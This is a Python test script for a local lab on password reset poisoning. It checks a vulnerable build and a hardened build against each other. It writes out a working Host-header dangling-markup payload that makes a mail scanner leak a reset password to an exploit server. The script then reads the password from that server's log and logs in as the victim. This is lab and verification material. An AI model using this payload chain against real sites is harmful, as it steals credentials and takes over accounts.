#!/usr/bin/env python3
"""End-to-end verification for the 'Password reset poisoning via dangling markup'
lab.

The chain, as driven here:

  1. ``POST /forgot-password`` on the vulnerable build with an arbitrary,
     non-numeric port in ``Host`` is accepted and the port lands in the mail.
  2. With the dangling-markup payload in ``Host`` the raw email view shows the
     injected ``'<a href="//exploit/?`` breaking out of the single-quoted
     attribute and swallowing the rest of the message (password included).
  3. The outbound mail scanner fetches that dangling URL, so the password
     shows up in the exploit server's access log.
  4. The attacker reads the password out of the log, logs in as carlos and
     gets carlos's account page.
  5. The hardened build rejects the same ``Host`` and never leaks anything.

Run with the three services up (see README):

    py tests/verify_password_reset_poisoning.py
"""
import http.client
import os
import re
import sys
import time
import urllib.parse

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

VULN = int(os.environ.get('LAB_PORT', '6920'))
SECURE = int(os.environ.get('SECURE_PORT', '6921'))
EXPLOIT = int(os.environ.get('EXPLOIT_PORT', '6922'))
LAB_HOST = os.environ.get('LAB_HOST', '127.0.0.1')
# Host the *scanner inside the lab container* should reach us on. Running the
# services directly this is 127.0.0.1:6922; under docker compose the lab
# container has to resolve the service name instead.
EXPLOIT_HOST = os.environ.get('EXPLOIT_HOST', '127.0.0.1:%d' % EXPLOIT)
# The canonical origin the hardened build is configured with.
SECURE_ORIGINS = [o for o in os.environ.get(
    'SECURE_ORIGINS', 'http://127.0.0.1:6921,http://localhost:6921').split(',') if o]
SCAN_WAIT = float(os.environ.get('SCAN_WAIT', '12'))
SCAN_POLL = float(os.environ.get('SCAN_POLL', '0.25'))

PASS = 0
FAIL = 0
TRANSCRIPT = []


def ok(label, extra=''):
    global PASS
    PASS += 1
    print('[OK]   %s%s' % (label, (' -- ' + extra) if extra else ''))


def bad(label, extra=''):
    global FAIL
    FAIL += 1
    print('[FAIL] %s%s' % (label, (' -- ' + extra) if extra else ''))


def record(text):
    TRANSCRIPT.append(text)


class Resp(object):
    def __init__(self, status, headers, body):
        self.status = status
        self.headers = headers
        self.body = body

    def get(self, name):
        name = name.lower()
        for k, v in self.headers:
            if k.lower() == name:
                return v
        return None

    def text(self):
        return self.body.decode('utf-8', 'replace')

    def header_block(self):
        return '\n'.join('%s: %s' % (k, v) for k, v in self.headers)


def request(port, method, path, body=None, headers=None, host=None):
    """Raw-ish HTTP request so we can set a hostile Host header verbatim."""
    conn = http.client.HTTPConnection('127.0.0.1', port, timeout=15)
    hdrs = dict(headers or {})
    if host is not None:
        hdrs['Host'] = host
    if body is not None and 'Content-Length' not in hdrs:
        hdrs['Content-Length'] = str(len(body))
    conn.putrequest(method, path, skip_host=(host is not None),
                    skip_accept_encoding=True)
    for k, v in hdrs.items():
        conn.putheader(k, v)
    conn.endheaders()
    if body:
        conn.send(body if isinstance(body, bytes) else body.encode())
    raw = conn.getresponse()
    data = raw.read()
    resp = Resp(raw.status, raw.getheaders(), data)
    conn.close()
    record('>>> %s %s (port %d, Host: %r)' % (method, path, port,
                                             hdrs.get('Host')))
    record('<<< %d' % resp.status)
    record(resp.header_block())
    record('')
    if data[:600]:
        record(data[:600].decode('utf-8', 'replace'))
        record('')
    return resp


def form(path, extra=None):
    body = urllib.parse.urlencode(extra or {})
    return body


def session(port):
    """First GET to pick up a session cookie."""
    r = request(port, 'GET', '/login')
    cookie = r.get('Set-Cookie') or ''
    sid = re.search(r'session=([^;]+)', cookie)
    return ('session=' + sid.group(1)) if sid else ''


def csrf_of(port, path='/forgot-password'):
    r = request(port, 'GET', path)
    m = re.search(r'name="csrf" value="([0-9a-f]+)"', r.text())
    cookie = r.get('Set-Cookie') or ''
    sid = re.search(r'session=([^;]+)', cookie)
    return (m.group(1) if m else ''), ('session=' + sid.group(1) if sid else '')


def reset_password(port, username, host, csrf, cookie):
    body = urllib.parse.urlencode({'username': username, 'csrf': csrf})
    return request(port, 'POST', '/forgot-password', body=body,
                   headers={'Cookie': cookie,
                            'Content-Type': 'application/x-www-form-urlencoded'},
                   host=host)


def reset_exploit_server():
    request(EXPLOIT, 'POST', '/reset', body='', headers={})


def inbox():
    r = request(EXPLOIT, 'GET', '/email')
    return r


def raw_email(idx):
    r = request(EXPLOIT, 'GET', '/email?raw=%d' % idx)
    return r.text()


def access_log():
    r = request(EXPLOIT, 'GET', '/log')
    return r.text()


def wait_for_scan(needle, timeout=SCAN_WAIT):
    """Poll the exploit server's log until `needle` shows up (or time out)."""
    deadline = time.time() + timeout
    last = ''
    while time.time() < deadline:
        last = access_log()
        if needle in last:
            return last
        time.sleep(SCAN_POLL)
    return last


# ---------------------------------------------------------------------------
# Tests
# ---------------------------------------------------------------------------

def test_1_baseline():
    print('\n-- 1. baseline: a legit reset works and lands in the inbox --')
    reset_exploit_server()
    csrf, cookie = csrf_of(VULN)
    if not csrf:
        bad('vulnerable build exposes a CSRF token')
        return
    ok('vulnerable build exposes a CSRF token')

    r = reset_password(VULN, 'wiener', '%s:%d' % (LAB_HOST, VULN), csrf, cookie)
    if r.status == 200:
        ok('reset request for wiener accepted')
    else:
        bad('reset request for wiener accepted', 'status=%d' % r.status)

    box = inbox().text()
    if 'wiener@' in box:
        ok('mail delivered to the exploit server inbox')
    else:
        bad('mail delivered to the exploit server inbox')

    raw = raw_email(0)
    if re.search(r'<a href=\'http://[^\']+/login\'>click here</a>', raw):
        ok('clean reset link is a normal single-quoted href')
    else:
        bad('clean reset link is a normal single-quoted href', raw[:160])
    m = re.search(r'new password: ([A-Za-z0-9_-]{6,})', raw)
    if m:
        ok('mail body carries the new password', m.group(1))
    else:
        bad('mail body carries the new password')


def test_2_arbitrary_port():
    print('\n-- 2. Host header: arbitrary port is accepted (bug #1) --')
    reset_exploit_server()
    csrf, cookie = csrf_of(VULN)
    r = reset_password(VULN, 'wiener', '%s:arbitraryport' % LAB_HOST, csrf, cookie)
    if r.status == 200:
        ok('non-numeric port in Host is accepted')
    else:
        bad('non-numeric port in Host is accepted', 'status=%d' % r.status)

    raw = raw_email(0)
    if ':arbitraryport/login' in raw:
        ok('the attacker-controlled port is reflected into the email body')
    else:
        bad('the attacker-controlled port is reflected into the email body',
            raw[:200])

    # A hostile hostname must still be refused -- only the port is unchecked.
    reset_exploit_server()
    csrf, cookie = csrf_of(VULN)
    r = reset_password(VULN, 'wiener', 'evil.example:80', csrf, cookie)
    if r.status == 400:
        ok('a foreign hostname is still rejected with 400')
    else:
        bad('a foreign hostname is still rejected with 400',
            'status=%d' % r.status)


def test_3_dangling_markup():
    print('\n-- 3. dangling markup breaks out of the href (bug #2) --')
    reset_exploit_server()
    csrf, cookie = csrf_of(VULN)
    payload = "%s:'<a href=\"//%s/?" % (LAB_HOST, EXPLOIT_HOST)
    r = reset_password(VULN, 'wiener', payload, csrf, cookie)
    if r.status == 200:
        ok('Host header with quotes and angle brackets is accepted')
    else:
        bad('Host header with quotes and angle brackets is accepted',
            'status=%d' % r.status)

    raw = raw_email(0)
    if "'<a href=\"//%s/?" % EXPLOIT_HOST in raw:
        ok('raw view contains the injected anchor (dangling markup)')
    else:
        bad('raw view contains the injected anchor (dangling markup)', raw[:240])

    # Everything after the injection -- the password -- is now inside the
    # attacker's URL, because the quote that opens it is never closed.
    m = re.search(r'new password: ([A-Za-z0-9_-]{6,})', raw)
    if not m:
        bad('password is present in the raw body')
        return
    password = m.group(1)
    marker = '<a href="//%s/?' % EXPLOIT_HOST
    tail = raw.split(marker, 1)[1] if marker in raw else ''
    if password in tail and tail:
        ok('the password falls inside the dangling attribute', password)
    else:
        bad('the password falls inside the dangling attribute')

    # The inbox view (DOMPurify) must NOT show the dangling anchor as markup.
    box = inbox().text()
    if 'data-dirty' in box:
        ok('inbox renders bodies through the DOMPurify data-dirty path')
    else:
        bad('inbox renders bodies through the DOMPurify data-dirty path')


def test_4_scanner_exfiltrates():
    print('\n-- 4. the mail scanner exfiltrates carlos\'s password --')
    reset_exploit_server()
    csrf, cookie = csrf_of(VULN)
    payload = "%s:'<a href=\"//%s/?" % (LAB_HOST, EXPLOIT_HOST)
    r = reset_password(VULN, 'carlos', payload, csrf, cookie)
    if r.status == 200:
        ok('reset for carlos accepted with the dangling Host')
    else:
        bad('reset for carlos accepted with the dangling Host',
            'status=%d' % r.status)

    raw = raw_email(0)
    m = re.search(r'new password: ([A-Za-z0-9_-]{6,})', raw)
    if not m:
        bad('carlos password visible in the raw mail')
        return
    password = m.group(1)
    ok('carlos password visible in the raw mail', password)

    log = wait_for_scan('login</a>')
    if not log:
        log = wait_for_scan('/?')
    if 'GET /?' in log:
        ok('mail scanner followed the dangling URL')
    else:
        bad('mail scanner followed the dangling URL', log[-300:])

    # Record the exfiltrated request line verbatim -- this is the finding.
    plain = log.replace('&quot;', '"').replace('&amp;', '&') \
                .replace('&lt;', '<').replace('&gt;', '>')
    chosen = ''
    for line in plain.splitlines():
        if 'GET /?' in line and len(line) > 40:
            if password in line:
                chosen = line.strip()
                break
            if not chosen:
                chosen = line.strip()
    if chosen:
        record('!!! EXFILTRATED REQUEST LINE (attacker access log):')
        record('    ' + chosen)
        record('')

    if password in log:
        ok('access log contains carlos\'s password (exfiltrated)')
    else:
        bad('access log contains carlos\'s password (exfiltrated)',
            log[-400:])

    # Attacker replays the stolen password.
    body = urllib.parse.urlencode({'username': 'carlos', 'password': password})
    r = request(VULN, 'POST', '/login', body=body,
                headers={'Content-Type': 'application/x-www-form-urlencoded'})
    if r.status == 302 and '/my-account' in (r.get('Location') or ''):
        ok('stolen password logs in as carlos')
    else:
        bad('stolen password logs in as carlos', 'status=%d' % r.status)
        return

    cookie = r.get('Set-Cookie') or ''
    sid = re.search(r'session=([^;]+)', cookie)
    if not sid:
        bad('login set a session cookie')
        return
    ok('login set a session cookie')

    acct = request(VULN, 'GET', '/my-account',
                   headers={'Cookie': 'session=' + sid.group(1)})
    if 'Your username is: carlos' in acct.text():
        ok('account takeover: carlos\'s account page renders')
    else:
        bad('account takeover: carlos\'s account page renders',
            acct.text()[:200])


def test_5_secure():
    print('\n-- 5. hardened build rejects the same attack --')
    reset_exploit_server()
    csrf, cookie = csrf_of(SECURE)
    if not csrf:
        bad('secure build exposes a CSRF token')
        return
    ok('secure build exposes a CSRF token')

    payload = "%s:'<a href=\"//%s/?" % (LAB_HOST, EXPLOIT_HOST)
    r = reset_password(SECURE, 'carlos', payload, csrf, cookie)
    if r.status == 400:
        ok('secure build rejects the dangling-markup Host with 400')
    else:
        bad('secure build rejects the dangling-markup Host with 400',
            'status=%d' % r.status)

    r = reset_password(SECURE, 'carlos', '%s:arbitraryport' % LAB_HOST, csrf, cookie)
    if r.status == 400:
        ok('secure build rejects the non-numeric port with 400')
    else:
        bad('secure build rejects the non-numeric port with 400',
            'status=%d' % r.status)

    # Even a technically valid host must not reach the mail: the link comes
    # from PUBLIC_ORIGIN, so the mail is built from the canonical origin.
    r = reset_password(SECURE, 'wiener', 'localhost:%d' % SECURE, csrf, cookie)
    if r.status == 200:
        ok('secure build still serves a valid reset for a valid Host')
    else:
        bad('secure build still serves a valid reset for a valid Host',
            'status=%d' % r.status)

    box = inbox().text()
    if 'wiener@' in box:
        raw = raw_email(0)
        if any("<a href='%s/login'" % o in raw for o in SECURE_ORIGINS):
            ok('secure mail uses the configured canonical origin')
        else:
            bad('secure mail uses the configured canonical origin', raw[:200])
        if "'<a href=" not in raw:
            ok('secure mail contains no dangling anchor')
        else:
            bad('secure mail contains no dangling anchor', raw[:240])
    else:
        bad('secure build still delivers mail for a valid request')

    log = wait_for_scan('GET /?', timeout=3)
    if 'GET /?' not in log:
        ok('no dangling request reached the exploit server from the secure build')
    else:
        bad('no dangling request reached the exploit server from the secure build',
            log[-300:])


def main():
    print('Target: vulnerable :%d   secure :%d   exploit :%d'
          % (VULN, SECURE, EXPLOIT))
    try:
        test_1_baseline()
        test_2_arbitrary_port()
        test_3_dangling_markup()
        test_4_scanner_exfiltrates()
        test_5_secure()
    except Exception as exc:                                  # noqa: BLE001
        import traceback
        traceback.print_exc()
        bad('verification run completed without an exception', repr(exc))

    print('\n%d passed, %d failed' % (PASS, FAIL))
    if FAIL == 0:
        print('RESULT: SOLVED')
    else:
        print('RESULT: FAILED')

    out = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                       'evidence', 'raw-verify-transcript.txt')
    try:
        os.makedirs(os.path.dirname(out), exist_ok=True)
        with open(out, 'w', encoding='utf-8') as fh:
            fh.write('Password reset poisoning via dangling markup -- raw transcript\n')
            fh.write('vulnerable :%d  secure :%d  exploit :%d\n\n'
                     % (VULN, SECURE, EXPLOIT))
            fh.write('\n'.join(TRANSCRIPT))
        print('transcript: %s' % out)
    except OSError as exc:
        print('could not write transcript: %s' % exc)

    return 0 if FAIL == 0 else 1


if __name__ == '__main__':
    sys.exit(main())
